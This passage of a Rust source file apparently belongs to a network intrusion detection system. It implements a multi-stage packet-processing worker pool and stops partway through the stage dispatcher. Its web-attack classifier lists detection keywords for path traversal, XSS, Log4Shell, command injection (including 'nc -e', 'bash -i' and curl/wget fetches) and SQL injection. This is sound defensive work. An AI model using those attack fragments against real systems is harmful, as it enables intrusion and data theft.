//! Worker thread pool for packet processing
//!
//! Manages multiple worker threads for parallel packet processing.
//!
//! ## Architecture
//!
//! - `WorkerPool`: Manages one or more `WorkerThread` instances, distributes packets
//! - `WorkerThread`: Single-threaded packet processor with all detection engines
//!
//! ## Pipeline Stage Order (v4 spec)
//!
//! 0. IP Filter - IP blocklist, GeoIP, threat intel IOCs
//! 1. Flow Tracking - connection state tracking
//! 2. Layer2 Detection - scans, DoS, brute force via vector similarity
//! 3. Signature Matching - Aho-Corasick + rule verification
//! 4. Protocol Analysis - HTTP/DNS/TLS/SSH parsers
//! 5. WASM Plugins - custom detection plugins (Rust/WASM)
//! 6. ML Anomaly Detection - flow-based scoring
//! 7. Correlation - DB write + alert generation (only if marked)
//!
//! Stage order is configurable via PipelineConfig::stage_order.
//! Each stage has pass_count and marked_count counters for debugging.

// Packet-path hardening (audit fix 18): code on this path must not panic —
// a panic is at best a dropped packet (panic_guard) and at worst fail-open —
// so panicking constructs and unchecked indexing are compile errors here.
// Tests are exempt (cfg_attr); arithmetic overflow is covered by the release
// profile's overflow-checks plus the catch boundaries, not by a lint.
#![cfg_attr(
    not(test),
    deny(
        clippy::unwrap_used,
        clippy::expect_used,
        clippy::panic,
        clippy::indexing_slicing,
        clippy::unreachable,
        clippy::todo,
        clippy::unimplemented
    )
)]

use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::Instant;
use serde::{Deserialize, Serialize};
use tracing::{trace, debug};

use crate::core::{PacketAnalysis, DetectionEvent, DetectionType, DetectionAction, Severity, Packet, AlertAnalyzer, AnalyzerDecision};
use crate::correlation::{CorrelationEngine, CorrelationConfig, CorrelationResult};
use crate::flow::{FlowTracker, FlowConfig};
use crate::ml::{MLEngine, MLConfig, AnomalyCategory};
use crate::ml::baseline::Baseline;
use crate::ml::features::FeatureExtractor;
use parking_lot::RwLock;
use crate::protocols::{ProtocolDetector, ProtocolConfig, ProtocolEvent, TlsEvent};
use crate::signatures::SignatureEngine;
use crate::signatures::matcher::{ProtocolContext, HttpContext, FlowState};
use crate::wasm::{WasmEngine, StageContext};

// IP filtering with GeoIP and threat intel (Stage 0)
use crate::ipfilter::{Worker as IpFilterWorker, IpFilter, IpFilterConfig};

// Layer 2-4 detection: scans, DoS, brute force (Stage 2) - uses layer234 module
use crate::layer234::Detector as Layer234Detector;

use super::pipeline::{PipelineConfig, PipelineStage, PipelineMetrics, StageProcessor};
#[cfg(feature = "profiling")]
use super::profiling::{PipelineProfiler, PipelineProfileSnapshot};

/// Worker pool configuration
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WorkerConfig {
    /// Number of worker threads (0 = auto)
    pub num_workers: usize,
    /// Queue depth per worker
    pub queue_depth: usize,
    /// Enable CPU affinity
    pub cpu_affinity: bool,
    /// Rules directory for signature matching
    #[serde(default)]
    pub rules_dir: Option<std::path::PathBuf>,
    /// Path to the SSL/TLS connection log (one JSON record per ClientHello:
    /// src/dst IP, SNI, JA3, cipher/version — no decryption). None = disabled.
    #[serde(default)]
    pub ssl_log: Option<std::path::PathBuf>,
}

impl Default for WorkerConfig {
    fn default() -> Self {
        Self {
            num_workers: 0, // Auto-detect
            queue_depth: 1000,
            cpu_affinity: false,
            rules_dir: Some("/var/lib/crmonban/data/rules".into()),
            ssl_log: None,
        }
    }
}

impl WorkerConfig {
    /// Get actual number of workers
    pub fn actual_workers(&self) -> usize {
        if self.num_workers == 0 {
            num_cpus::get().max(1)
        } else {
            self.num_workers
        }
    }
}

/// Single worker thread that processes packets through the detection pipeline
///
/// Each WorkerThread has its own instances of all detection engines.
/// For parallel processing, create multiple WorkerThread instances via WorkerPool.
#[allow(dead_code)]
pub struct WorkerThread {
    /// Configuration
    config: WorkerConfig,
    /// Packets processed counter
    packets_processed: Arc<AtomicU64>,
    /// Events generated counter
    events_generated: Arc<AtomicU64>,
    /// Worker busy time (nanoseconds)
    busy_time_ns: Arc<AtomicU64>,
    /// Total time (nanoseconds)
    total_time_ns: Arc<AtomicU64>,
    /// Start time
    start_time: Instant,

    // Stage 0: IP Filtering (includes GeoIP + threat intel IOCs)
    ipfilter_worker: IpFilterWorker,
    /// IP filter configuration for stage processing
    ipfilter_config: IpFilterConfig,

    // Stage 1: Flow Tracking
    flow_tracker: FlowTracker,

    // Stage 2: Layer 2-4 Detection (scans, DoS, brute force)
    layer234_detector: Layer234Detector,

    // Stage 3: Signature Matching
    signature_engine: Option<SignatureEngine>,

    // Stage 4: Protocol Analysis
    protocol_detector: ProtocolDetector,

    // Stage 5: WASM Plugin Processing
    wasm_engine: WasmEngine,

    // Accumulated stage context for WASM plugins
    stage_context: StageContext,

    // Stage 6: ML Anomaly Detection
    ml_engine: MLEngine,

    // Stage 7: Correlation
    correlation_engine: CorrelationEngine,

    // Alert Analyzer - decides block/continue after detection events
    alert_analyzer: AlertAnalyzer,

    /// Phase 2b: "normal" traffic baseline, learned here (stage 6) from
    /// full-pipeline-clean flows and queried early to fast-path normal flows.
    /// Behind an Arc<RwLock> so it can be shared across workers and read early.
    normal_model: Arc<RwLock<Baseline>>,
    /// Feature extractor used for the normal-model learning path.
    normal_extractor: FeatureExtractor,

    /// Per-stage metrics (basic counters)
    stage_metrics: PipelineMetrics,
    /// Last metrics log time
    last_metrics_log: Instant,

    /// Pipeline profiler with histogram-based latency tracking
    #[cfg(feature = "profiling")]
    profiler: PipelineProfiler,
}

/// Learn each clean flow into the normal-traffic baseline once, when it reaches
/// this many packets — enough to capture the flow's established shape without
/// over-weighting long flows or learning from a bare handshake.
const NORMAL_LEARN_AT_PACKET: u64 = 8;

/// Minimum learned samples before the normal model is trusted to fast-path flows
/// (cold start fully inspects until then).
const NORMAL_MIN_SAMPLES: u64 = 1000;

/// Anomaly threshold (z-score): a flow scoring at or above this is NOT treated as
/// normal and stays on the full inspection path. Conservative; tunable in 2b.3.
const NORMAL_ANOMALY_THRESHOLD: f32 = 3.0;

/// A flow needs at least this many packets before the model scores it — its
/// feature shape is meaningless on a bare handshake.
const NORMAL_SCORE_MIN_PACKET: u64 = 4;

/// The cargo feature(s) that gate a pipeline stage's real behavior, with their
/// compile-time status in THIS build. `cfg!` is resolved by the compiler, so the
/// string reflects what was actually built — a stage whose feature is `off` is
/// compiled out (a no-op pass-through), which is exactly what the trace needs to
/// show between stages. Stages with no cargo gate (always compiled) return `—`.
fn stage_feature_gates(stage: PipelineStage) -> String {
    let g = |name: &str, on: bool| format!("{}={}", name, if on { "on" } else { "off" });
    let gates: Vec<String> = match stage {
        PipelineStage::IpFilter => vec![g("threat-intel", cfg!(feature = "threat-intel"))],
        PipelineStage::FlowTracker => vec![g("flow-tracking", cfg!(feature = "flow-tracking"))],
        PipelineStage::Layer234Detect => vec![
            g("extra234", cfg!(feature = "extra234")),
            g("extra34", cfg!(feature = "extra34")),
        ],
        PipelineStage::SignatureMatching => vec![
            g("signatures", cfg!(feature = "signatures")),
            g("hyperscan", cfg!(feature = "hyperscan")),
        ],
        PipelineStage::ProtocolAnalysis => vec![g("protocols", cfg!(feature = "protocols"))],
        PipelineStage::WasmPlugins => vec![],
        PipelineStage::MLDetection => vec![
            g("ml-detection", cfg!(feature = "ml-detection")),
            g("ml-advanced", cfg!(feature = "ml-advanced")),
        ],
        PipelineStage::Correlation => vec![g("correlation", cfg!(feature = "correlation"))],
    };
    if gates.is_empty() {
        "—".to_string()
    } else {
        gates.join(" ")
    }
}

/// Parse an HTTP request payload into a signature `ProtocolContext` so the
/// signature stage can scope sticky-buffer content (http.uri / http.header /
/// http.host / http.user_agent) to the right field. Returns `None` for anything
/// that doesn't start with an HTTP method (binary, responses, non-HTTP).
fn build_sig_http_context(payload: &[u8]) -> ProtocolContext {
    if payload.len() < 5 {
        return ProtocolContext::None;
    }
    let head_end = payload
        .windows(4)
        .position(|w| w == b"\r\n\r\n")
        .unwrap_or(payload.len());
    let head = payload.get(..head_end).unwrap_or(payload);
    let nl = head.iter().position(|&b| b == b'\n').unwrap_or(head.len());
    let request_line = trim_cr(head.get(..nl).unwrap_or(head));

    let mut parts = request_line.splitn(3, |&b| b == b' ');
    let method = parts.next().unwrap_or(&[]);
    let uri = parts.next().unwrap_or(&[]);
    if !is_http_method(method) {
        return ProtocolContext::None;
    }

    let headers: &[u8] = head.get(nl + 1..).unwrap_or(&[]);
    ProtocolContext::Http(HttpContext {
        uri: Some(uri.to_vec()),
        method: Some(method.to_vec()),
        headers: Some(headers.to_vec()),
        host: header_value(headers, b"host:"),
        user_agent: header_value(headers, b"user-agent:"),
    })
}

/// Append one SSL/TLS connection record (a JSON line) to the ssl log. This is the
/// cleartext handshake fingerprint only — NO decryption, no URL/body. One record
/// per ClientHello (i.e. per connection). Best-effort: a write error is ignored so
/// recording never affects packet processing. dst_ip distinguishes a local web
/// server from one on another host; the record shape is identical for both.
fn record_ssl_connection(
    path: &std::path::Path,
    packet: &Packet,
    sni: Option<&str>,
    ja3: &str,
    versions: &[u16],
    cipher_suites: &[u16],
) {
    let rec = serde_json::json!({
        "ts": chrono::Utc::now().to_rfc3339(),
        "src_ip": packet.src_ip().to_string(),
        "dst_ip": packet.dst_ip().to_string(),
        "dst_port": packet.dst_port(),
        "sni": sni,
        "ja3": ja3,
        "tls_versions": versions,
        "cipher_suites": cipher_suites,
        // NFQUEUE stream origin (null for passive af_packet): which hook/queue and
        // the per-chain mark — so multiplexed streams are distinguishable.
        "nf_hook": packet.nf_hook(),
        "queue": packet.queue_num(),
        "nfmark": packet.nfmark(),
    })
    .to_string();
    use std::io::Write;
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(f, "{}", rec);
    }
}

/// Whether a flow counts as established for `flow:established` rules.
///
/// - TCP: the handshake completed (state `Established`).
/// - UDP: packets have been seen in both directions. UDP has no handshake, so a
///   reply is the only evidence the peer is real. A one-way datagram does not
///   count, which keeps a single spoofed packet from matching an `established`
///   rule.
///
/// This used to be TCP `Established` only, so no UDP rule with
/// `flow:established` could ever match. (`Flow::is_established` is not used
/// here: it is true for a UDP flow from its first packet.)
fn signature_flow_established(flow: &crate::core::Flow) -> bool {
    // One definition for "established", shared with the ban gate (audit 4.1).
    flow.two_way_confirmed()
}

/// Longest prefix of `s` that is at most `max_bytes` long and ends on a char
/// boundary, with control characters escaped.
///
/// Text parsed from the wire is attacker-controlled: it can hold multi-byte
/// characters (or U+FFFD from a lossy decode), so slicing it at a fixed byte
/// offset can panic, and it can hold ESC or newlines, which must not reach a
/// log or event message raw.
fn wire_text_prefix(s: &str, max_bytes: usize) -> String {
    let mut end = max_bytes.min(s.len());
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    s.get(..end).unwrap_or(s).escape_debug().to_string()
}

fn trim_cr(line: &[u8]) -> &[u8] {
    match line.split_last() {
        Some((&b'\r', rest)) => rest,
        _ => line,
    }
}

fn is_http_method(m: &[u8]) -> bool {
    const METHODS: [&[u8]; 9] = [
        b"GET", b"POST", b"HEAD", b"PUT", b"DELETE", b"OPTIONS", b"PATCH", b"TRACE", b"CONNECT",
    ];
    METHODS.iter().any(|&x| x == m)
}

/// Value of the header whose name (lowercase, with trailing `:`) matches, with
/// surrounding whitespace trimmed.
fn header_value(headers: &[u8], name_lower: &[u8]) -> Option<Vec<u8>> {
    for line in headers.split(|&b| b == b'\n') {
        let line = trim_cr(line);
        let n = name_lower.len();
        if line.len() > n && line.get(..n).is_some_and(|p| p.eq_ignore_ascii_case(name_lower)) {
            let rest = line.get(n..).unwrap_or(&[]);
            let v = rest
                .iter()
                .position(|&b| b != b' ')
                .and_then(|s| rest.get(s..))
                .unwrap_or(&[]);
            return Some(v.to_vec());
        }
    }
    None
}

/// Load the signature engine from the first existing rules directory: the
/// configured path (a deployed install), then the in-repo / common locations so
/// the shipped rules actually load in dev and test instead of silently finding
/// nothing at a path that doesn't exist.
fn load_signature_engine(configured: Option<&std::path::Path>) -> Option<SignatureEngine> {
    let mut candidates: Vec<std::path::PathBuf> = Vec::new();
    if let Some(dir) = configured {
        candidates.push(dir.to_path_buf());
    }
    candidates.push(std::path::PathBuf::from("rules"));
    candidates.push(std::path::PathBuf::from("data/rules"));
    candidates.push(std::path::PathBuf::from("/etc/crmonban/rules"));

    for dir in candidates {
        if dir.exists() {
            if let Some(engine) = SignatureEngine::load_from_dir(&dir) {
                // Address/port matching stays ON (the SignatureConfig default).
                // It was once disabled here as "filtered upstream", but for
                // IP-reputation rules (Spamhaus DROP, ET COMPROMISED, CINS) the
                // address list IS the whole signature, and port-scoped rules
                // (e.g. "-> $HOME_NET 20222") have no other gate: with the check
                // off, ~440 net-list rules matched every lab packet once each.
                // HOME_NET/EXTERNAL_NET default to "any", so direction variables
                // cost nothing while literal CIDR lists and ports stay enforced.
                return Some(engine);
            }
        }
    }
    None
}

/// Percent-decode (`%XX` and `+`) and lowercase a URI, so an encoded or
/// mixed-case web-attack payload isn't hidden from the keyword match. Invalid
/// `%` sequences are left as-is. Decoded bytes are mapped to chars 1:1 (Latin-1),
/// which is fine for matching ASCII attack keywords.
fn normalize_uri(uri: &str) -> String {
    let b = uri.as_bytes();
    let mut out = String::with_capacity(b.len());
    let mut i = 0;
    while let Some(&c) = b.get(i) {
        match c {
            b'%' => match (b.get(i + 1).copied().and_then(hex_val), b.get(i + 2).copied().and_then(hex_val)) {
                (Some(h), Some(l)) => {
                    out.push((h * 16 + l) as char);
                    i += 3;
                }
                _ => {
                    out.push('%');
                    i += 1;
                }
            },
            b'+' => {
                out.push(' ');
                i += 1;
            }
            c => {
                out.push(c as char);
                i += 1;
            }
        }
    }
    out.to_lowercase()
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

/// Classify a web attack in an already-decoded, lowercased request target.
/// Returns the detection type and a human label, or None.
fn detect_web_attack(s: &str) -> Option<(DetectionType, &'static str)> {
    // Path traversal + sensitive-file access. `..%2f` / `..%5c` catch a
    // double-encoded sequence that single-pass decoding leaves as %2f / %5c.
    if s.contains("../")
        || s.contains("..\\")
        || s.contains("..%2f")
        || s.contains("..%5c")
        || s.contains("/etc/passwd")
        || s.contains("/etc/shadow")
        || s.contains("/proc/self/")
        || s.contains("/windows/win.ini")
        || s.contains("boot.ini")
        || s.contains("file://")
    {
        return Some((DetectionType::PathTraversal, "Path traversal / LFI"));
    }
    // XSS — input is already decoded + lowercased, so match decoded lowercase.
    // Covers injected tags, event handlers (the `<img ... onerror=>` /
    // `<svg onload=>` vectors a `<script`-only check misses), and script sinks.
    if s.contains("<script")
        || s.contains("javascript:")
        || s.contains("<img")
        || s.contains("<svg")
        || s.contains("<iframe")
        || s.contains("onerror=")
        || s.contains("onload=")
        || s.contains("onmouseover=")
        || s.contains("onfocus=")
        || s.contains("onclick=")
        || s.contains("ontoggle=")
        || s.contains("onanimationstart=")
        || s.contains("document.cookie")
        || s.contains("data:text/html")
    {
        return Some((DetectionType::Xss, "Cross-site scripting"));
    }
    // Log4Shell / JNDI injection — typically arrives in a header (User-Agent,
    // X-Forwarded-For, ...), which is why scanning headers matters.
    if s.contains("${jndi")
        || s.contains("jndi:ldap")
        || s.contains("jndi:rmi")
        || s.contains("jndi:dns")
    {
        return Some((DetectionType::ExploitAttempt, "Log4Shell/JNDI"));
    }
    // Command injection — high-signal shell metacharacter + command combinations
    // only (bare `$(` / `curl http` are skipped: too common in benign JS bodies).
    if s.contains(";cat /")
        || s.contains("|cat /")
        || s.contains("&&cat /")
        || s.contains("`id`")
        || s.contains("$(id")
        || s.contains("$(whoami")
        || s.contains(";uname")
        || s.contains("|uname")
        || s.contains("/bin/sh")
        || s.contains("/bin/bash")
        || s.contains("nc -e")
        || s.contains("bash -i")
        || s.contains(";wget http")
        || s.contains(";curl http")
    {
        return Some((DetectionType::CommandInjection, "Command injection"));
    }
    // SQL injection — boolean / union / error-based / time-based + schema probing.
    let sqli = (s.contains("union") && s.contains("select"))
        || (s.contains("select") && s.contains(" from "))
        || s.contains("' or ")
        || s.contains("\" or ")
        || s.contains(" or 1=1")
        || s.contains("'='")
        || s.contains("' and ")
        || s.contains("'--")
        || s.contains("'#")
        || s.contains("; drop ")
        || s.contains("; exec")
        || s.contains("xp_cmdshell")
        || s.contains("sleep(")
        || s.contains("benchmark(")
        || s.contains("pg_sleep")
        || s.contains("waitfor delay")
        || s.contains("information_schema")
        || s.contains("extractvalue(")
        || s.contains("updatexml(")
        || s.contains("load_file(")
        || s.contains("into outfile")
        || s.contains("into dumpfile");
    if sqli {
        return Some((DetectionType::SqlInjection, "SQL injection"));
    }
    None
}

impl WorkerThread {
    /// Create a new worker thread
    // Init-time only (engine startup): a detector that cannot be built must
    // fail loud here, never per packet.
    #[allow(clippy::expect_used)]
    pub fn new(config: WorkerConfig) -> Self {
        // Stage 3: load signatures from the configured dir, or a known fallback.
        let signature_engine = load_signature_engine(config.rules_dir.as_deref());

        // Stage 0: Create IP filter with default settings
        // Note: Threat intel IOCs and GeoIP are loaded via load_threat_intel()
        let ip_filter = IpFilter::new();
        let ipfilter_worker = IpFilterWorker::new(ip_filter);

        Self {
            config,
            packets_processed: Arc::new(AtomicU64::new(0)),
            events_generated: Arc::new(AtomicU64::new(0)),
            busy_time_ns: Arc::new(AtomicU64::new(0)),
            total_time_ns: Arc::new(AtomicU64::new(0)),
            start_time: Instant::now(),

            // Stage 0: IP Filtering
            ipfilter_worker,
            ipfilter_config: IpFilterConfig::default(),

            // Stage 1: Flow Tracking
            flow_tracker: FlowTracker::new(FlowConfig::default()),

            // Stage 2: Layer 2-4 Detection (scans, DoS, brute force).
            // Build via `build_with_config` so the crvecdb signature index is
            // populated with the default scan/connect/brute-force vectors —
            // `build()` alone leaves the index EMPTY, so `match_signature` can
            // never hit and the detector falls back to heuristics only.
            layer234_detector: {
                let l234_config = crate::layer234::Config::default();
                crate::layer234::DetectorBuilder::from_config(&l234_config)
                    .build_with_config(&l234_config)
                    .expect("Failed to create Layer234Detector")
            },

            // Stage 3: Signature Matching
            signature_engine,

            // Stage 4: Protocol Analysis
            protocol_detector: ProtocolDetector::new(ProtocolConfig::default()),

            // Stage 5: WASM Plugin Processing
            wasm_engine: WasmEngine::new(),

            // Accumulated stage context for WASM plugins
            stage_context: StageContext::new(),

            // Stage 6: ML Anomaly Detection
            ml_engine: MLEngine::new(MLConfig::default()),

            // Stage 7: Correlation
            correlation_engine: CorrelationEngine::new(CorrelationConfig::default()),

            // Alert Analyzer
            alert_analyzer: AlertAnalyzer::default(),

            // Phase 2b: normal-traffic baseline + its feature extractor
            normal_model: Arc::new(RwLock::new(Baseline::new())),
            normal_extractor: FeatureExtractor::new(),

            stage_metrics: PipelineMetrics::new(),
            last_metrics_log: Instant::now(),

            #[cfg(feature = "profiling")]
            profiler: PipelineProfiler::new(),
        }
    }

    /// Process a packet and return generated events
    ///
    /// Uses PacketAnalysis pipeline: each stage receives PacketAnalysis,
    /// may add events/update flow, and returns it for the next stage.
    ///
    /// Pipeline order defined by config.stage_order:
    /// Default v4 order: IpFilter → Flow → Scan → DoS → Brute → Sig → Proto → WASM → ML → Corr
    pub async fn process(&mut self, packet: Packet, config: &PipelineConfig) -> Vec<DetectionEvent> {
        let start = Instant::now();

        // Create PacketAnalysis - the data container passed between stages
        let mut analysis = PacketAnalysis::new(packet);

        // Reset stage context for this packet
        self.stage_context = StageContext::new();

        // 2b.3 in-pipeline fast-path: once the model scores a flow normal (after
        // FlowTracker), skip the HEAVY stages for that flow's packets. The cheap
        // detectors (IP filter, flow, Layer234 scans, signatures) still run, so a
        // normal-looking flow that trips a signature is still caught.
        let mut skip_heavy = false;

        if config.trace_packets {
            let p = &analysis.packet;
            eprintln!(
                "[trace] pkt {} {}:{} -> {}:{} {:?} — entry",
                p.id,
                p.src_ip(),
                p.src_port(),
                p.dst_ip(),
                p.dst_port(),
                p.protocol()
            );
        }

        // Process through each stage in configured order
        for stage in &config.stage_order {
            // Skip disabled stages
            if !config.is_stage_enabled(*stage) {
                if config.trace_packets {
                    eprintln!(
                        "[trace] pkt {}   {:?} [{}]: disabled (config)",
                        analysis.packet.id,
                        stage,
                        stage_feature_gates(*stage)
                    );
                }
                continue;
            }

            // Skip the heavy stages for model-scored-normal flows.
            if skip_heavy
                && matches!(
                    *stage,
                    PipelineStage::ProtocolAnalysis
                        | PipelineStage::WasmPlugins
                        | PipelineStage::MLDetection
                )
            {
                if config.trace_packets {
                    eprintln!(
                        "[trace] pkt {}   {:?} [{}]: SKIPPED (model-normal fast-path)",
                        analysis.packet.id,
                        stage,
                        stage_feature_gates(*stage)
                    );
                }
                continue;
            }

            // Check if previous stage requested early exit
            if !analysis.should_continue() {
                trace!("Pipeline stopped early at {:?}", stage);
                break;
            }

            let stage_start = Instant::now();
            let events_before = analysis.event_count();

            // Process through the appropriate stage
            analysis = self.process_stage(*stage, analysis, config).await;

            // 2b.3: right after flow tracking, score the flow against the learned
            // baseline; if normal, skip the heavy stages below for this packet.
            if *stage == PipelineStage::FlowTracker {
                skip_heavy = self.score_flow_normal(&analysis);
            }

            // Calculate if this stage marked the packet (added events)
            let stage_marked = analysis.event_count() > events_before;

            if config.trace_packets {
                eprintln!(
                    "[trace] pkt {}   {:?} [{}]: +{}ev verdict={}",
                    analysis.packet.id,
                    stage,
                    stage_feature_gates(*stage),
                    analysis.event_count() - events_before,
                    analysis.verdict
                );
            }

            // Update stage metrics
            let stage_latency_ns = stage_start.elapsed().as_nanos() as u64;
            if let Some(metrics) = self.stage_metrics.get(*stage) {
                metrics.record_pass();
                metrics.record_time(stage_latency_ns);
                if stage_marked {
                    metrics.record_marked();
                }
            }

            // Record to profiler histogram (when profiling feature is enabled)
            #[cfg(feature = "profiling")]
            if let Some(profile) = self.profiler.stage(*stage) {
                profile.record(stage_latency_ns);
                if stage_marked {
                    profile.record_marked();
                }
            }

            // If detection events were added, consult alert analyzer
            if stage_marked {
                let decision = self.alert_analyzer.analyze(&mut analysis).await;
                match decision {
                    AnalyzerDecision::RemoveFlow => {
                        // Remove from flow tracking
                        if let Some(ref flow) = analysis.flow {
                            self.flow_tracker.remove_flow(&flow.key);
                        }
                        // Stop processing further stages
                        analysis.stop();
                        trace!("Alert analyzer: RemoveFlow - stopping pipeline");
                        break;
                    }
                    AnalyzerDecision::Continue => {
                        // Continue to next stage
                    }
                }
            }
        }

        // Extract final events from analysis
        let events = analysis.take_events();

        // Update global counters
        self.packets_processed.fetch_add(1, Ordering::Relaxed);
        self.events_generated.fetch_add(events.len() as u64, Ordering::Relaxed);

        let elapsed = start.elapsed().as_nanos() as u64;
        self.busy_time_ns.fetch_add(elapsed, Ordering::Relaxed);
        self.total_time_ns.store(
            self.start_time.elapsed().as_nanos() as u64,
            Ordering::Relaxed,
        );

        // Record total pipeline latency to profiler
        #[cfg(feature = "profiling")]
        self.profiler.record_total(elapsed);

        // Log stage metrics periodically (every 10 seconds)
        if self.last_metrics_log.elapsed().as_secs() >= 10 {
            #[cfg(feature = "profiling")]
            self.profiler.log_summary();

            #[cfg(not(feature = "profiling"))]
            self.stage_metrics.log_summary();

            self.last_metrics_log = Instant::now();
        }

        events
    }

    /// Process a packet and return the full PacketAnalysis
    ///
    /// Unlike `process()` which returns only events, this returns the complete
    /// PacketAnalysis including the verdict. Use this when you need to check
    /// the verdict for blocking decisions (e.g., NFQUEUE integration).
    pub async fn process_full(&mut self, packet: Packet, config: &PipelineConfig) -> PacketAnalysis {
        let start = Instant::now();

        // Test-only trip wire for the pipeline's panic-containment test.
        // Compiled out of every non-test build.
        #[cfg(test)]
        if packet.payload() == b"__crmonban_panic__" {
            panic!("test-injected worker panic");
        }

        // Create PacketAnalysis - the data container passed between stages
        let mut analysis = PacketAnalysis::new(packet);

        // Reset stage context for this packet
        self.stage_context = StageContext::new();

        // 2b.3 in-pipeline fast-path: once the model scores a flow normal (after
        // FlowTracker), skip the HEAVY stages for that flow's packets. The cheap
        // detectors (IP filter, flow, Layer234 scans, signatures) still run, so a
        // normal-looking flow that trips a signature is still caught.
        let mut skip_heavy = false;

        if config.trace_packets {
            let p = &analysis.packet;
            eprintln!(
                "[trace] pkt {} {}:{} -> {}:{} {:?} — entry",
                p.id,
                p.src_ip(),
                p.src_port(),
                p.dst_ip(),
                p.dst_port(),
                p.protocol()
            );
        }

        // Process through each stage in configured order
        for stage in &config.stage_order {
            // Skip disabled stages
            if !config.is_stage_enabled(*stage) {
                if config.trace_packets {
                    eprintln!(
                        "[trace] pkt {}   {:?} [{}]: disabled (config)",
                        analysis.packet.id,
                        stage,
                        stage_feature_gates(*stage)
                    );
                }
                continue;
            }

            // Skip the heavy stages for model-scored-normal flows.
            if skip_heavy
                && matches!(
                    *stage,
                    PipelineStage::ProtocolAnalysis
                        | PipelineStage::WasmPlugins
                        | PipelineStage::MLDetection
                )
            {
                if config.trace_packets {
                    eprintln!(
                        "[trace] pkt {}   {:?} [{}]: SKIPPED (model-normal fast-path)",
                        analysis.packet.id,
                        stage,
                        stage_feature_gates(*stage)
                    );
                }
                continue;
            }

            // Check if previous stage requested early exit
            if !analysis.should_continue() {
                trace!("Pipeline stopped early at {:?}", stage);
                break;
            }

            let stage_start = Instant::now();
            let events_before = analysis.event_count();

            // Process through the appropriate stage
            analysis = self.process_stage(*stage, analysis, config).await;

            // 2b.3: right after flow tracking, score the flow against the learned
            // baseline; if normal, skip the heavy stages below for this packet.
            if *stage == PipelineStage::FlowTracker {
                skip_heavy = self.score_flow_normal(&analysis);
            }

            // Calculate if this stage marked the packet (added events)
            let stage_marked = analysis.event_count() > events_before;

            if config.trace_packets {
                eprintln!(
                    "[trace] pkt {}   {:?} [{}]: +{}ev verdict={}",
                    analysis.packet.id,
                    stage,
                    stage_feature_gates(*stage),
                    analysis.event_count() - events_before,
                    analysis.verdict
                );
            }

            // Update stage metrics
            let stage_latency_ns = stage_start.elapsed().as_nanos() as u64;
            if let Some(metrics) = self.stage_metrics.get(*stage) {
                metrics.record_pass();
                metrics.record_time(stage_latency_ns);
                if stage_marked {
                    metrics.record_marked();
                }
            }

            // Record to profiler histogram (when profiling feature is enabled)
            #[cfg(feature = "profiling")]
            if let Some(profile) = self.profiler.stage(*stage) {
                profile.record(stage_latency_ns);
                if stage_marked {
                    profile.record_marked();
                }
            }

            // If detection events were added, consult alert analyzer
            if stage_marked {
                let decision = self.alert_analyzer.analyze(&mut analysis).await;
                match decision {
                    AnalyzerDecision::RemoveFlow => {
                        // Remove from flow tracking
                        if let Some(ref flow) = analysis.flow {
                            self.flow_tracker.remove_flow(&flow.key);
                        }
                        // Stop processing further stages
                        analysis.stop();
                        trace!("Alert analyzer: RemoveFlow - stopping pipeline");
                        break;
                    }
                    AnalyzerDecision::Continue => {
                        // Continue to next stage
                    }
                }
            }
        }

        // Update global counters
        self.packets_processed.fetch_add(1, Ordering::Relaxed);
        self.events_generated.fetch_add(analysis.event_count() as u64, Ordering::Relaxed);

        let elapsed = start.elapsed().as_nanos() as u64;
        self.busy_time_ns.fetch_add(elapsed, Ordering::Relaxed);
        self.total_time_ns.store(
            self.start_time.elapsed().as_nanos() as u64,
            Ordering::Relaxed,
        );

        // Record total pipeline latency to profiler
        #[cfg(feature = "profiling")]
        self.profiler.record_total(elapsed);

        // Phase 2b — learn the "normal" baseline from full-pipeline-clean flows.
        // A flow that reaches this packet with no detection events is clean (the
        // flow cache short-circuits flagged flows before they re-enter the
        // pipeline). Learn once per flow, when it reaches a representative packet
        // count, so we neither over-weight long flows nor learn bare handshakes.
        // 2b.2 — mark the flow good for the in-kernel bypass only if the in-loop
        // gate scored it normal AND no stage flagged it (the cheap detectors still
        // ran, so a normal-looking flow that trips a signature is not bypassed).
        // 2b.1 — learn this clean flow into the baseline at a representative count.
        if analysis.events.is_empty() {
            if skip_heavy {
                analysis.fast_path_good = true;
            }
            if let Some(ref flow) = analysis.flow {
                if flow.fwd_packets + flow.bwd_packets == NORMAL_LEARN_AT_PACKET {
                    let features = self.normal_extractor.extract(flow);
                    self.normal_model.write().update(&features);
                }
            }
        }

        if config.trace_packets {
            eprintln!(
                "[trace] pkt {} — final verdict={} events={} fast_path_good={}\n",
                analysis.packet.id,
                analysis.verdict,
                analysis.events.len(),
                analysis.fast_path_good
            );
        }

        // Return the full analysis (not just events)
        analysis
    }

    /// Shared "normal" traffic baseline (Phase 2b) — learned here from clean
    /// flows, exposed for early scoring (2b.2) and observability.
    pub fn normal_model(&self) -> Arc<RwLock<Baseline>> {
        self.normal_model.clone()
    }

    /// 2b.3: score a flow against the learned baseline. Returns true when the
    /// model is trained, the flow has enough shape, and its features are not
    /// anomalous — i.e. the flow looks normal and may skip the heavy stages.
    fn score_flow_normal(&mut self, analysis: &PacketAnalysis) -> bool {
        let features = match analysis.flow {
            Some(ref flow)
                if flow.fwd_packets + flow.bwd_packets >= NORMAL_SCORE_MIN_PACKET =>
            {
                self.normal_extractor.extract(flow)
            }
            _ => return false,
        };
        let model = self.normal_model.read();
        model.is_ready(NORMAL_MIN_SAMPLES)
            && !model.is_anomalous(&features, NORMAL_ANOMALY_THRESHOLD)
    }

    /// Process a single pipeline stage
    ///
    /// Dispatches to the appropriate stage processor.
    /// Most stages use the StageProcessor trait; some have custom logic.
    ///
    /// This method is public to enable per-stage timing and instrumentation.
    pub async fn process_stage(
        &mut self,
        stage: PipelineStage,
        mut analysis: PacketAnalysis,
        _config: &PipelineConfig,
    ) -> PacketAnalysis {
        match stage {
            // Stage 0: IP Filtering (includes GeoIP + threat intel IOCs)
            PipelineStage::IpFilter => {
                trace!("Stage 0: IP filtering");
                self.ipfilter_worker.process(analysis, &self.ipfilter_config).await
            }

